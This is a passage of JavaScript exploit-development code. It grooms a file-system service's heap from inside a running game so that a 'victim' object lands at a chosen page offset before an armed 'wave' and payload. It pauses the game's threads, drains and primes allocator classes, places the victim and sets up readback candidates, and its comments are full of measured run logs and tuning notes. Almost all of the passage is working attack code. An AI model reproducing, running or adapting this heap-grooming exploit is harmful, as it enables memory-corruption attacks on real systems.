                " first=" + (beforeFirst.ok && afterFirst.ok ?
                signedHex(afterFirst.free - beforeFirst.free) : "?") +
                " second=" + (afterFirst.ok && afterSecond.ok ?
                signedHex(afterSecond.free - afterFirst.free) : "?") +
                " total=" + (beforeFirst.ok && afterSecond.ok ?
                signedHex(afterSecond.free - beforeFirst.free) : "?") +
                " sessions=" + liveSessions);
        } else {
            if (firstGroup.ok) {
                closePopulation(firstGroup.arenas);
            }

            if (secondGroup.ok) {
                closePopulation(secondGroup.arenas);
            }

            note("PIPELINE: the run anchor was not opened (" +
                (firstGroup.ok ? secondGroup.detail : firstGroup.detail) +
                "), the prime can move the front");
        }
    }

    /*
     * The window passes, serial: they eat the hold's echo plus the faucet's refill,
     * and its first front is the boundary whose chunk 0 the recycle hands to the victim.
     * Every pass pays the settle: the first covers the hold's dust, the retries cover the
     * previous pass's closes. A failed pass's lights go back -- their chunks
     * re-enter the lake, the slots stay bounded, and the next settle absorbs the return;
     * a held attempt stays held through the wave, because the lake stays drained exactly
     * as long as its eaters hold it.
     */
    /*
     * The prime, 2026-12-11 (ALLOC-78). A close of mass shifts the front's INDEX without
     * touching its rate: pass 1, which follows no release, fronts at a median of 76 lights,
     * while pass 2, always preceded by a teardown, fronts at a median of 58 and twice as often
     * under 60 -- and the two pass-3 fronts on record both landed at index 0. Pass 1 never
     * benefits from that, so this opens a batch on the main arena and closes it again before
     * the window starts: the chunks churn the class's bins, the free returns to where it was,
     * and the geometry above page P never moves (the effect crosses arenas -- the teardowns
     * that produced it churned one table and the next pass fronted on another). The batch is
     * sized to the observed releases (172-232 lights) while staying clear of the window floor;
     * a prime that would dig into the room is skipped rather than half-done.
     */
    if (EARLY_PRIME_PASS_ONE) {
        const primeStart = sampleFree(readerSession, packet);
        const primeDig = EARLY_PRIME_LIGHTS * LIGHT_BYTES_ESTIMATE;

        if (!primeStart.ok || primeStart.free - primeDig < MIX_FINE_FLOOR_BYTES + 0x40000) {
            note("Priming the class: skipped, free=" + (primeStart.ok ? hex(primeStart.free) : "?") +
                " leaves no room for " + EARLY_PRIME_LIGHTS + " lights above the floor");
        } else {
            const primed = await batchOpenLights(arena, EARLY_PRIME_LIGHTS, borrowThreadScheduling());

            /*
             * The close goes through the teardown path on purpose. The counter is back at +2 ms
             * (ALLOC-61, ALLOC-69), so nothing needs waiting for the level's sake -- but every
             * teardown that ever shifted a front early ran this path, with its three-second
             * settle floor and its landing watch. A bare close here would change two things at
             * once, and a null result could not say whether the close failed or the settle was
             * the missing ingredient.
             */
            if (primed.length > 0) {
                await closePassAndMeasure(primed, packet, readerSession, "Priming the class",
                                          primeStart.free, false);
            }

            const primeAfter = sampleFree(readerSession, packet);

            note("Priming the class: opened " + primed.length + "/" + EARLY_PRIME_LIGHTS +
                " lights and closed them through the teardown path, free " +
                hex(primeStart.free) + " -> " + (primeAfter.ok ? hex(primeAfter.free) : "?") +
                " -- the bins are churned, the level is back");
        }
    }

    /*
     * The run anchor's release: the top-up runs first, while the run is still held, so the
     * front's path scratch finds a live class-42 chunk and its array demand is the one that
     * materialises the deferred three-page return. Closing the second group then frees the
     * run as the last three-page block before the window; the first group is already closed.
     */
    if (runAnchor) {
        const topUp = EARLY_RUN_ANCHOR_TOPUP ? topUpClass42(packet, "topup") : "topup=off";
        const closed = closeChildren(runAnchor.arenas[0].session, runAnchor.objects, packet);

        closePopulation(runAnchor.arenas);

        const released = sampleFree(readerSession, packet);

        note("Releasing the run anchor: closed=" + closed + "/" + runAnchor.objects.length +
            " " + topUp + " free=" + (released.ok ? hex(released.free) : "?") +
            " -- the run is the last three-page block before the window");
        runAnchor = null;
    }

    let victim = null;
    let spentAttempts = 0;
    let readbackCandidates = [];

    /* The spent passes' total eaten, for the miss exit's tell: a window that drilled its
     * whole multi-pass budget without a front says the supply outlasted it -- on the
     * settled boots the front came at pass 2-3, so a miss means the lake was refilling
     * during the run (measured: log 180534 drilled 792 without a floor). */
    let windowLightsEaten = 0;

    /* The refill race's bail counter: two full floor passes without a front means the
     * supply outlasts the drill (ALLOC-59: a missed window's returned gross is the next
     * entry's standing stock), and a front resets it -- the recycle-miss chains keep
     * their attempts. */
    let floorStopsInARow = 0;


    /*
     * A floor-declined pass costs only the settle: the previous pass's closes are still
     * flying back (measured: the returns take ~2 s, the flat free of log 162916's e2), so
     * the loop may run more passes than it spends attempts -- the recycled returns are the
     * fine phase's runway, and the outer bound keeps the settle loop finite.
     */
    for (let pass = 1; pass <= EARLY_VICTIM_ATTEMPTS * 4 && spentAttempts < EARLY_VICTIM_ATTEMPTS && !victim; pass++) {
        await waitMs(EARLY_WINDOW_SETTLE_MS);

        /* The pass's start free, against the previous pass's floor-stop. The returns land
         * in the FS's batch pass (~5 s, not with the closes), so a pass that starts at the
         * floor would eat the landing MID-PASS and recycle it -- the measured treadmill:
         * only the first pass drills (~196 slots, the full room), the later ones ~120
         * (log 194623: e2/e3/e4 all started at 0x7f4f0, the floor itself). A pass that has
         * not recovered spins for free instead: no attempt spent, no gross to poison the
         * next entry with, and the spent pass that follows drills the full room. */
        const passStart = sampleFree(readerSession, packet);

        if (passStart.ok && passStart.free < MIX_FINE_FLOOR_BYTES + EARLY_PASS_RECOVER_BYTES) {
            note("Hunting the boundary (pass " + pass + "): the batch pass has not landed yet, no attempt spent");
            continue;
        }

        note("Hunting the boundary (pass " + pass + "): starting from free=" + (passStart.ok ? hex(passStart.free) : "?"));

        const mini = saturateSpanClass(readerSession, packet, windowArena, "Hunting the boundary (pass " + pass + ")",
                                       MIX_FINE_FLOOR_BYTES, EARLY_FINE_MAX_LIGHTS, true);

        if (!mini.boundary && mini.entries.length === 0) {
            note("Hunting the boundary (pass " + pass + "): the floor declines every open (the returns are still in flight); no attempt spent");
            continue;
        }

        spentAttempts++;
        windowLightsEaten += mini.entries.length;

        if (!mini.boundary) {
            floorStopsInARow++;

            if (floorStopsInARow >= EARLY_WINDOW_FLOOR_BUDGET) {
                note("Hunting the boundary (pass " + pass + "): " + floorStopsInARow + " floor passes without a front (budget " +
                    EARLY_WINDOW_FLOOR_BUDGET + ") -- the supply outlasts the drill;" +
                    " bailing to keep the next entry's poison under its cap");
                break;
            }

            note("Hunting the boundary (pass " + pass + "): spent " + mini.entries.length +
                " lights without a front" +
                (mini.entries.length === EARLY_FINE_MAX_LIGHTS ? ", the cap" : "") +
                "; the lights go back, settle and re-mini");

            const tearDown = windowIndex + 1 < windowArenas.length;

            await closePassAndMeasure(mini.entries, packet, readerSession,
                                      "Hunting the boundary (pass " + pass + ")", mini.startFree, tearDown);

            if (tearDown) {
                windowIndex++;
                windowArena = windowArenas[windowIndex];
                note("Hunting the boundary (pass " + pass + "): the arena is gone, pass " +
                    (pass + 1) + " re-mines on a fresh one");
            }

            continue;
        }

        /*
         * The multi-anchor: the faucet can put a chunk on the freelist's head between the
         * boundary and the anchor's open (measured: the coin flip lost at ~40 chunks a
         * second, log 162916), and the first anchor then eats the faucet's chunk instead
         * of the boundary's span's next slot -- the close kills the span and the recycle
         * reads "check". The extra holders eat whatever else lands and take the span's next
         * slots: any holder keeps the span alive through the boundary's close.
         */
        floorStopsInARow = 0;

        /* The return-recarve's stock drain: the anchor holds the boundary's slab's four free
         * chunks and closes with the boundary in the frame; the window's earlier lights pair
         * up inside their slabs, so an odd count leaves four class-51 chunks free, and one
         * extra light fills them. The victim's open then finds the class empty and carves the
         * boundary's returned page. The recycle path keeps its multi-anchor defence. */
        const anchors = mini.anchor ? [mini.anchor] : [];
        let anchorExtras = 0;

        if (EARLY_RETURN_RECARVE) {
            anchorExtras = mini.entries.length % 2;
        } else {
            anchorExtras = EARLY_ANCHOR_EXTRAS;
        }

        for (let extra = 0; extra < anchorExtras; extra++) {
            const extraBefore = sampleFree(readerSession, packet);
            const opened = openDomainCommand(windowArena.session, windowArena.root, LIGHT_CMD, packet);
            const extraAfter = sampleFree(readerSession, packet);

            if (opened.ok) {
                anchors.push({session: windowArena.session, object: opened.object});
                note("Draining the class-51 stock: entries=" + mini.entries.length +
                    " front@" + mini.entries.length +
                    " parity=" + anchorExtras + " extra=" + extra +
                    " delta=" + (extraBefore.ok && extraAfter.ok
                    ? signedHex(extraAfter.free - extraBefore.free) : "?"));
            }
        }

        if (!EARLY_RETURN_RECARVE && anchors.length < 2) {
            note("Hunting the boundary (pass " + pass + "): only " + anchors.length +
                " holders, the span's survival rides the single anchor");
        }

        const named = await nameVictim(readerSession, packet, windowArena, mini.boundary,
                                       anchors.length > 0 ? anchors[0] : null);

        if (named.ok && named.entry) {
            for (const light of mini.entries) {
                mixLights.push(light);
            }

            for (const anchor of anchors) {
                mixLights.push(anchor);
            }

            victim = named.entry;
            note("Hunting the boundary (pass " + pass + "): " +
                (EARLY_RETURN_RECARVE ? "VICTIM RE-CARVED, the boundary's slab" :
                    "VICTIM RECYCLED, the boundary's chunk 0") + " at P+0x1000 is hers");

            /*
             * The span fill, opened as the readback fan-out: the victim took chunk 0, these
             * take the rest, so the span is complete and every chunk the aim can reach has a
             * candidate to name it. The fork opens its targets for exactly this reason and
             * reads them back as the candidates, so the population is not an extra cost.
             */
            const fanoutBefore = sampleFree(readerSession, packet);

            for (let extra = 1; extra < READBACK_FANOUT; extra++) {
                const opened = openDomainCommand(windowArena.session, windowArena.root,
                                                 HEAVY_CMD, packet);

                if (!opened.ok) {
                    note("Filling the victim's span: candidate " + extra +
                        " failed, result=" + hex(opened.result) +
                        " transport=" + hex(opened.transport));
                    break;
                }

                readbackCandidates.push({session: windowArena.session, object: opened.object});
            }

            const fanoutAfter = sampleFree(readerSession, packet);

            note("Filling the victim's span: candidates=" + (readbackCandidates.length + 1) +
                "/" + READBACK_FANOUT + " delta=" +
                (fanoutBefore.ok && fanoutAfter.ok ?
                    signedHex(fanoutAfter.free - fanoutBefore.free) : "?") +
                " free=" + (fanoutAfter.ok ? hex(fanoutAfter.free) : "?"));
            break;
        }

        if (named.ok) {
            /* The recycle's gate: a page-sized reading says every holder missed and the
             * boundary's slab went back to the buddy -- this victim is not at P+0x1000.
             * The take loop already closed its failed takes, so there is nothing to free
             * here unless the open itself failed. */
            if (named.entry) {
                closeDomainObjectNow(arena.session, named.entry.object, packet);
            }

            note("Hunting the boundary (pass " + pass + "): the " +
                (EARLY_RETURN_RECARVE ? "re-carve" : "recycle") + " read delta=" +
                (named.delta === null ? "?" : signedHex(named.delta)) +
                (EARLY_RETURN_RECARVE ? " (the slab did not dissolve, the block was taken)" :
                    " (the slab went back, not a recycle)") +
                "; the lights go back, settle and re-mini");
        } else {
            note("Hunting the boundary (pass " + pass + "): the victim open failed; the lights go back, settle and retry");
        }

        for (const light of mini.entries) {
            closeDomainObjectNow(light.session, light.object, packet);
        }

        /* The anchors' closes kill the boundary's span (the boundary is already closed by
         * the recycle), so its pages join the head and the next pass re-carves the same
         * run -- the geometry re-derives instead of drifting upward. */
        for (const anchor of anchors) {
            closeDomainObjectNow(anchor.session, anchor.object, packet);
        }
    }

    if (!victim) {
        /* The window missed on every pass: a measured outcome, not a failure. The caller
         * skips the wave (the aim would hit dead space) and the cleanup returns the boot.
         * The sample is fresh, so the pin's bracket below reads the pin alone. */
        const missed = sampleFree(readerSession, packet);

        return {ok: true, stage: "window",
            detail: "no front in " + EARLY_VICTIM_ATTEMPTS + " attempts; the window drilled " +
                windowLightsEaten + " lights -- the lake was refilling during the run, let the game settle and resend",
            synchronizer, single, children, victim: null, mixLights,
            hold: held.hold, fine: held.fine, last: missed.ok ? missed : last};
    }

    /*
     * The partition probe (ALLOC-75): the class-51 stock is per session, so the twenty arenas
     * the population already holds are twenty supplies we have never touched -- every light this
     * pipeline ever opened went to the main arena or a window arena. One light per arena, costed
     * against the free counter, says whether a population table serves span chunks at all, and
     * `front` on one of them says it has class-51 state but no stock of its own. It runs after
     * the outcome is decided, so it cannot disturb the geometry it is meant to inform.
     */
    if (PARTITION_PROBE && population.length > 0) {
        const findings = [];

        for (const probeArena of population.slice(0, PARTITION_PROBE_ARENAS)) {
            const before = sampleFree(readerSession, packet);
            const opened = openDomainCommand(probeArena.session, probeArena.root, LIGHT_CMD, packet);
            const after = sampleFree(readerSession, packet);

            if (!opened.ok) {
                findings.push("open-failed");
                continue;
            }

            const cost = before.ok && after.ok ? classifyTargetCost(before.free - after.free, LIGHT_BYTES_ESTIMATE) : "unknown";
            findings.push(cost);

            if (closeDomainObjectNow(probeArena.session, opened.object, packet) !== 0) {
                findings.push("close-failed");
            }
        }

        const cached = findings.filter(cost => cost === "cached").length;
        note("Probing the population's partitions: " + cached + " cached of " + findings.length +
            " arenas -- " + findings.join(",") +
            (cached > 0 ? " (stock lives on population tables)" : " (no class-51 stock on population tables)"));
    }

    /* The post-window sample: the pipeline's wave gate and the pin's bracket both read
     * from here, and the passes' consumption belongs above the wave's floor, not inside
     * the pin's delta. */
    const placed = sampleFree(readerSession, packet);

    return {ok: true, stage: "placed", detail: "recycled at the fine front",
        synchronizer, single, children, victim, mixLights, hold: held.hold, fine: held.fine,
        readbackCandidates, last: placed.ok ? placed : last};
}

async function runGroomingPipeline(readerSession, packet) {
    let last = sampleFree(readerSession, packet);
    const sampleEntry = last.ok ? last.free : 0;

    if (!last.ok) {
        note("PIPELINE: entry read failed (" + last.detail + ")");
        return;
    }

    /*
     * The attribution instrument (ALLOC-45): the frozen window at rest is class-silent, so
     * whatever the class-51 cache gains during the pipeline is the echo of our own steps --
     * and the boundary where its counter drops names the step that paid it. A class-2 step
     * (hole, sync, parking) has no business moving the 51-family counter: a drop there is
     * the deposit landing, not consumption.
     */
    let classCounters = readAllocationCounters(readerSession, packet);

    if (classCounters === null) {
        note("class counters unavailable: the step boundaries read the free counter only");
    } else {
        note("class baseline: " + classCounters.map(value => value.toString(16)).join(","));
    }

    const step = async (label, sample, remark) => {
        let movers = "";

        if (classCounters !== null) {
            const counters = readAllocationCounters(readerSession, packet);

            if (counters === null) {
                movers = " classes=read-error";
            } else {
                const moved = describeClassMovers(classCounters, counters);
                classCounters = counters;
                movers = moved ? " classes=" + moved : "";
            }
        }

        await log(describeStep(label, last, sample, remark) + movers);
    };

    const arena = createArena(packet);

    if (!arena) {
        note("PIPELINE: could not open the arena session");
        return;
    }

    note("Recounting the entry heap: free=" + hex(last.free) + " arena root=" + hex(arena.root));

    /*
     * The entry drain, in lights. The span class serves its own arena before it takes
     * pages, and that arena carried ~270 chunks (measured 2026-12-08): every span-class open
     * is served from it and never reaches the run the aim needs. The drain empties it here,
     * where the heap can afford ~2 MiB held. It runs in lights because one session carries
     * 499 of them, so the session ceiling that stopped the 13:40 storage drain (27 arenas,
     * then the freeze after the arm) never comes into play. The first light that charges
     * pages marks the arena's end; from there every span-class allocation carves fresh, and
     * the leftovers the grooming itself creates are all the late mix has to clean.
     */
    /*
     * The entry drain returns: the repaint theory said the game's boot aftermath would
     * refill the cache before the victim could use the drained state, but the 14:46 full
     * chain measured the opposite (372 entry lights, nine seconds of pipeline, then a mix
     * crossing at just 13), while the runs without it never cross (17:02 chat and 19:01
     * persist: 76 late lights, crossing none both times). It also only fits here: the
     * crossing costs ~2.7 MiB of opens and the entry is the last moment the free budget
     * can pay that, before the hold and the burst take the headroom.
     */
    /*
     * The lead: a moment of live game so the boot aftermath finishes its allocations -- the
     * ones that subsidized every unfrozen drain -- before the pause locks the arena in.
     */
    if (PAUSE_GAME_THREADS && FREEZE_LEAD_MS > 0) {
        await waitMs(FREEZE_LEAD_MS);

        const leadAfter = sampleFree(readerSession, packet);

        note("freeze lead: " + FREEZE_LEAD_MS + "ms live, free " + hex(last.free) +
            " -> " + (leadAfter.ok ? hex(leadAfter.free) : "?"));
        last = leadAfter;
    }

    /*
     * The freeze, at arrival (the operator's call, 2026-12-09): the storm the late mix fights
     * is the game's own frees -- the cancel's unwind still handing chunks back to the span
     * class while the pipeline runs. Freezing before the entry drain stops both directions:
     * the drain measures the arrival depth frozen, nothing refills behind it, and the mix
     * crosses against silence. Every exit must resume -- the finally is the last resort, the
     * deep-boot exit and the readback resume explicitly. The release itself no longer depends
     * on the game's traffic: it runs inside the wave, from our own workers, so a frozen game
     * changes nothing about it.
     */
    /*
     * E3: the pause experiment's window. The freeze starts the instant the entry drain has
     * crossed: the arena stands empty, and nothing refills it while the game is frozen, so
     * the late mix inherits the drained state instead of the ~80 chunks the pipeline used to
     * let the game put back (STATE-31: the mix's boundary follows the reflux, and it moves on
     * its own while the budget moves with the free counter -- escalating the keep against
     * that unbounded tail lost twice). The finally is the only exit: a pause leaked past an
     * exception or an early return would leave the game frozen behind the payload. The wave's
     * release is in band and unaffected by the freeze: it closes the block from our workers,
     * not through the game's traffic.
     */
    let fired;
    let pausedGame = null;
    let resumedGame = false;

    if (PAUSE_GAME_THREADS) {
        const threads = listGameThreads();
        const selfTid = getCurrentThreadId();

        if (threads) {
            pausedGame = pauseGameThreads(threads, selfTid);
            note("Pausing the game: threads=" + threads.length +
                " paused=" + pausedGame.paused.length +
                " failures=" + pausedGame.failures.length +
                " self=0x" + selfTid.toString(16));

            for (const failure of pausedGame.failures) {
                note("Pausing the game: handle=0x" + failure.handle.toString(16) +
                    " stage=" + failure.stage +
                    " rc=0x" + failure.rc.toString(16) +
                    " prio=" + failure.priority +
                    " core=" + failure.core);
            }

            /*
             * No retry: the refused handle refused again under a four-round spaced retry
             * (two runs, 2026-12-09, rc 0xfa01 every time -- ALLOC-42), so the pause lever
             * is dead for it and the deposit it leaks is fought with the window's size
             * instead. The failure note stays: the handle that resists is the one that funds
             * the late mix's stock, and its identity belongs in every run's log.
             */
        } else {
            note("Pausing the game: the thread list is unavailable, the pipeline runs unpaused");
        }
    } else {
        /* The mode marker: without it, an unfrozen log reads like a pre-freeze-era run in the
         * corpus. */
        note("Unfrozen comparison run: the game stays live through the pipeline");
    }

    /*
     * The silence bench, before anything of ours allocates: with the game frozen and the
     * pipeline idle, the counter's own drift is the measurement ALLOC-73 leaves open. Flat
     * twice means the frozen arena deposits nothing and the window's supply was stock the
     * drain never exhausted; a climb names the resistant thread's rate and the freeze is not
     * the lever. It sits here because the drain comes next and would dirty the reading.
     */
    if (SILENCE_BENCH) {
        const benchReadings = [];

        for (const windowMs of SILENCE_BENCH_WINDOWS_MS) {
            const probe = await probeSilenceWindow(readerSession, packet, windowMs);

            if (probe.delta === null) {
                benchReadings.push("+" + windowMs + "ms:read-error");
                continue;
            }

            const rate = probe.delta / (windowMs / 1000) / LIGHT_BYTES_ESTIMATE;

            benchReadings.push("+" + windowMs + "ms:" + signedHex(probe.delta) +
                " (~" + rate.toFixed(1) + " lights/s)");
        }

        let gameLabel;

        if (pausedGame && pausedGame.paused.length > 0) {
            gameLabel = "frozen";
        } else {
            gameLabel = "live";
        }

        note("Silence bench (game " + gameLabel + "): " + benchReadings.join(" ") +
            (pausedGame && pausedGame.paused.length === 0 ? " -- the pause did not take" : ""));
    }

    /*
     * The entry drain is OFF (2026-12-11, ALLOC-80 and the 13-run census). It was the level
     * oracle of a model we no longer hold: the drain's depth does not reduce the stock the
     * window faces, its crossing does not predict that stock, and what it leaves unconsumed the
     * hold eats anyway -- `drain + hold = entry - keep`, a fixed total, so removing it changes
     * the room by nothing. Its 100 lights cost ~1.4 s of serial server time each run.
     *
     * What it does cost to remove is the only CLASSIFIED consumption before page P: the hold
     * opens in batches and never reads the per-object cost, so a lean boot that starts carving
     * pages inside the hold would now do so silently. That is the trade, and the `exact`
     * landings of the fence and page P are the tell -- they go inexact if a stray carve has
     * moved the buddy's head.
     */
    let preDrain = ENTRY_DRAIN ?
        saturateSpanClass(readerSession, packet, arena, "Draining the span arena",
                          ACTIVE_ENTRY_DRAIN_FLOOR_BYTES, ENTRY_DRAIN_MAX_LIGHTS) :
        {entries: [], boundary: null, anchor: null, startFree: last.ok ? last.free : null};
    /* The attempts' light counts, for the exit's regime tell: a re-drain that eats the full
     * budget again says the storm shaved nothing (a standing lake), a shorter one says the
     * troughs are moving and a resend can catch one. */
    const deepAttemptCounts = [preDrain.entries.length];

    for (let deepRetry = 1; !preDrain.boundary && deepRetry <= ENTRY_DEEP_RETRY_BUDGET; deepRetry++) {
        /* The failed drain's lights go back and the game gets its threads: the freeze's
         * starved catch-up is the only incinerator (every close of ours returns), but it can
         * only eat what has landed -- so the poll comes first (the counter's climb IS the
         * landing's signal) and the storm's seconds come after it, on the landed stock. */
        await closePassAndMeasure(preDrain.entries, packet, readerSession, "Retrying the drain (cycle " + deepRetry + ")", preDrain.startFree);

        if (PAUSE_GAME_THREADS && pausedGame && pausedGame.paused.length > 0) {
            resumeGameThreads(pausedGame);
            note("Retrying the drain (cycle " + deepRetry + "): the threads come back, the poll waits for the landing");
        }

        let recovered = sampleFree(readerSession, packet);
        let pollSpent = 0;

        while (recovered.ok && pollSpent < EARLY_DEEP_RETRY_POLL_MS &&
               recovered.free < ACTIVE_ENTRY_DRAIN_FLOOR_BYTES + EARLY_DEEP_RETRY_RECOVER_BYTES) {
            await waitMs(EARLY_DEEP_RETRY_POLL_STEP_MS);
            pollSpent += EARLY_DEEP_RETRY_POLL_STEP_MS;
            recovered = sampleFree(readerSession, packet);
        }

        note("Retrying the drain (cycle " + deepRetry + "): the recycled budget landed at " + (recovered.ok ? hex(recovered.free) : "?") +
             " after " + pollSpent + " ms of poll");

        const stormStart = sampleFree(readerSession, packet);

        if (EARLY_DEEP_RETRY_EAT_MS > 0) {
            await waitMs(EARLY_DEEP_RETRY_EAT_MS);
        }

        const stormEnd = sampleFree(readerSession, packet);
        const eaten = stormStart.ok && stormEnd.ok ? stormStart.free - stormEnd.free : null;

        note("Retrying the drain (cycle " + deepRetry + "): " + (EARLY_DEEP_RETRY_EAT_MS / 1000) +
             " s of game time moved the counter by " + (eaten === null ? "?" : signedHex(-eaten)) +
             (eaten !== null && eaten > 0 ? " (~" + Math.round(eaten / 0x1C48) + " lights eaten)" : ""));

        if (PAUSE_GAME_THREADS) {
            const retryThreads = listGameThreads();
            const retryTid = getCurrentThreadId();

            if (retryThreads) {
                pausedGame = pauseGameThreads(retryThreads, retryTid);
                /* The dance's resume must not leak into the finally's guard: the new pause
                 * owns the end-of-run resume again. */
                resumedGame = false;
                note("Retrying the drain (cycle " + deepRetry + "): freezing the game again, threads=" + retryThreads.length +
                     " paused=" + pausedGame.paused.length +
                     " failures=" + pausedGame.failures.length);
            }
        }

        preDrain = saturateSpanClass(readerSession, packet, arena, "Retrying the drain (cycle " + deepRetry + ")",
                                     ACTIVE_ENTRY_DRAIN_FLOOR_BYTES,
                                     ENTRY_DRAIN_MAX_LIGHTS);
        deepAttemptCounts.push(preDrain.entries.length);
    }

    const entryLights = preDrain.entries.slice();

    if (preDrain.boundary) {
        entryLights.push(preDrain.boundary);
    }

    last = sampleFree(readerSession, packet);

    /*
     * The crossed drain is a quiet moment under the held freeze: the line waits one display
     * frame so the operator watches the verdict before the shaping starts. The refusal path
     * keeps STATE-33's rule -- an awaited line there became a 6.5 s starved catch-up that put
     * the re-freeze in the middle of an allocation storm (log 191055) -- so it stays
     * fire-and-forget and the exit's resume flushes it instead.
     */
    const drainSummary = describeStep("Draining the span arena", last, last,
                                      "lights=" + (preDrain.boundary ? entryLights.length - 1 : entryLights.length) +
        " crossing=" + (preDrain.boundary ? "yes" : "none"));

    if (preDrain.boundary) {
        await log(drainSummary);
    } else {
        note(drainSummary);
    }

    if (INVENTORY_PROBE) {
        probeSpanInventory("after-entry-drain", readerSession, packet, arena,
                           INVENTORY_PROBE_STEP_CAP);
    }

    /*
     * The deep-boot verdict. A drain that stopped without a boundary measured an arena the
     * entry budget cannot empty (>= 373 chunks, logs 090219 and 092008), and the audit's
     * deep-boot ledger says nothing after this point recovers it: the mix would inherit the
     * deep arena with a ~31-light budget and no crossing can happen. Stop before the freeze
     * and the shaping, release what the drain holds, and say the next step out loud. The
     * advice is honest about the two regimes the logs measured: the in-run retry and the
     * resend both cure the fresh-ish boot (ALLOC-56: a refusal crossed at 145 one gap later
     * -- the storm ate the recycled head down to its last ~142), but an idle menu's storm is
     * THIN (log 175722: the re-drain re-ate the full recycled 372 and never touched the
     * slots), and a boot refused twice is past every in-run lever -- the reboot resets the
     * lake to the fresh ~400.
     */
    if (!preDrain.boundary && SHORT_ENTRY_DRAIN && ENTRY_DRAIN) {
        /*
         * The short drain's normal exit: no front is the expected shape, not a refusal. The
         * drain spent its budget on the class-51 supply it uses and the window inherits the
         * rest of the coverage; the crossing this run logs is the drained count, which keeps
         * the lake reading the corpus already carries.
         */
        note("The short drain stopped at its budget: " + entryLights.length +
            " lights, no front -- the window carries the forage; free=" +
            (last.ok ? hex(last.free) : "?"));
    }

    if (!preDrain.boundary && !SHORT_ENTRY_DRAIN) {
        /* The regime tell: every attempt eating the same full budget means the storm shaved
         * nothing -- the menu has no work to burn and the lake is standing; anything shorter
         * means the troughs moved under us and a resend can catch one (measured: logs 180410
         * to 181330 refused flat, 180534 caught a trough at 200). */
        const standingLake = deepAttemptCounts.length > 1 &&
            deepAttemptCounts.every(count => count === deepAttemptCounts[0]);

        note("The lake outlasted the drain: " + entryLights.length +
            " lights without a front; the arena is past the budget." +
            (standingLake ?
                " The lake is standing (every cycle ate the same full budget; the menu has no work to burn): make the game work -- load a save, then resend -- or reboot." :
                " The troughs are moving: resend once and the retry may catch one; a second flat refusal means reboot."));

        /* The freeze precedes the drain now, so this exit must hand the game back itself:
         * the shared finally below never runs on this path. */
        if (PAUSE_GAME_THREADS && pausedGame && pausedGame.paused.length > 0) {
            const resumedDeep = resumeGameThreads(pausedGame);

            resumedGame = true;
            note("Resuming the game: threads=" + pausedGame.paused.length +
                " failures=" + resumedDeep.failures.length);
        }

        await closePassAndMeasure(entryLights, packet, readerSession, "Refusing the drain", preDrain.startFree);
        closeHandle(arena.session);

        /*
         * The refusal used to return with the heap still at the floor, and the next chained run
         * then started starved: nine of thirteen chained runs on 2026-12-10 arrived at
         * 0x94d80 and refused without measuring anything. Recover before leaving, to the same
         * target the normal exit uses, so a refusal costs one run and not a reboot.
         */
        const settled = await reconcileHeap(readerSession, packet,
                                            Math.max(ENTRY_FREE_MIN, sampleEntry - RECOVERY_SLACK));

        await log("Recovering the heap after the refusal: free=" + hex(settled.free) +
            " entry=" + hex(sampleEntry) +
            " recovered=" + (settled.ok ? "yes/" + settled.attempts : "no/" + settled.attempts) +
            " curve=" + curveText(settled) +
            " drift=" + (settled.ok ? hex(settled.free - sampleEntry) : "?"));
        return;
    }

    /*
     * The admission rule: a crossing that is TOO DEEP is as condemned as no crossing -- the
     * depth is the server-congestion reading that predicts the mix's stock (ALLOC-47).
     */
    const admissionCrossing = preDrain.boundary ? entryLights.length - 1 : entryLights.length;

    if (admissionCrossing > ADMISSION_MAX_CROSSING) {
        let admissionVerdict;

        if (ADMISSION_REFUSE_DEEP_CROSSING) {
            admissionVerdict = "a congested arrival predicts a stock the mix cannot out-drain. Reboot and resend.";
        } else {
            admissionVerdict = "refusal off (recalibration run): the boot continues, this crossing rides with its mix outcome.";
        }

        await log("The crossing is deep: " + admissionCrossing +
            " lights, past the rule's " + ADMISSION_MAX_CROSSING +
            " -- " + admissionVerdict);

        /*
         * Only the refusal closes and returns. With the experiment on, the freeze stays held,
         * the drain's lights stay owned by the pipeline cleanup, and the boot runs the shaping
         * exactly like an admitted crossing.
         */
        if (ADMISSION_REFUSE_DEEP_CROSSING) {
            if (PAUSE_GAME_THREADS && pausedGame && pausedGame.paused.length > 0) {
                const resumedAdmission = resumeGameThreads(pausedGame);

                resumedGame = true;
                note("Resuming the game: threads=" + pausedGame.paused.length +
                    " failures=" + resumedAdmission.failures.length);
            }

            await closePassAndMeasure(entryLights, packet, readerSession, "Refusing the admission", preDrain.startFree);
            closeHandle(arena.session);
            return;
        }
    }

    /*
     * The pin burst is declared at the pipeline's scope because the cleanup below the try
     * releases it unconditionally: a const inside the try leaves the cleanup's reference
     * unbound whenever the try ends before the pin step. releaseBurst accepts null.
     *
     * The placement's arrays are hoisted for the same reason, whichever chain produced
     * them: the late chain assigns them as it always did, the EARLY_VICTIM chain receives
     * its own from runEarlyVictimPlacement and never touches the rest. The failure paths
     * below still release them one burst at a time, and their forEach and releaseBurst calls
     * are no-ops on the empty and null defaults.
     */
    let pin = null;
    let synchronizer = null;
    let single = null;
    let children = null;
    let edge = null;
    let fine = null;
    let hold = [];
    let victim = null;
    let readbackVictims = [];
    let targeted = null;
    let pageBlock = null;
    let plan = null;
    let windowArenas = [];
    /* The gap's fence and the pressure: every arena the population opened, closed with the rest. */
    const population = [];
    const mixLights = [];
    const targets = [];
    const light = [];
    const groups = [];
    const parking = [];
    let earlyFailed = false;

    try {

        /*
         * The early chain plans nothing: its keep is the wave's own slack, so the plan stays
         * with the late chain that consumes it.
         */
        if (!EARLY_VICTIM) {
            plan = planGroom(last.free);

            note("Planning the groom: pages=" + plan.pagesFree + " slack=" + hex(plan.slack) +
                " align=" + plan.alignObjects + " span=" + plan.spanPages +
                " keep=" + plan.keepPages +
                " target=" + hex(TARGET_BYTES_ESTIMATE));
        }

        /*
         * Armed here, before the shaping: every session clone costs 0x1c0 in the FS heap, and
         * paying for the guards' and drainers' between the mix and the release would land inside
         * the window the wave is about to measure.
         */
        const armed = preparePlacementWave(readerSession);
        let wave = null;

        if (armed.ok) {
            wave = armed;
            note("Arming the solver wave: guards=" + armed.guards.length +
                " drainers=" + armed.drainers.length +
                " signal=" + hex(armed.signal) +
                " mountObjId=" + armed.mountObjId +
                " armCommit=0x" + (armed.armCommit >>> 0).toString(16) +
                "/" + armed.armCommitMs + "ms scheduling=" +
                armed.guards[0].worker.scheduling.priority + "," +
                armed.guards[1].worker.scheduling.priority + "," +
                armed.trigger.scheduling.priority + "/core" + armed.scheduling.core +
                " blocks=" + armed.dirtyWrites);
        } else {
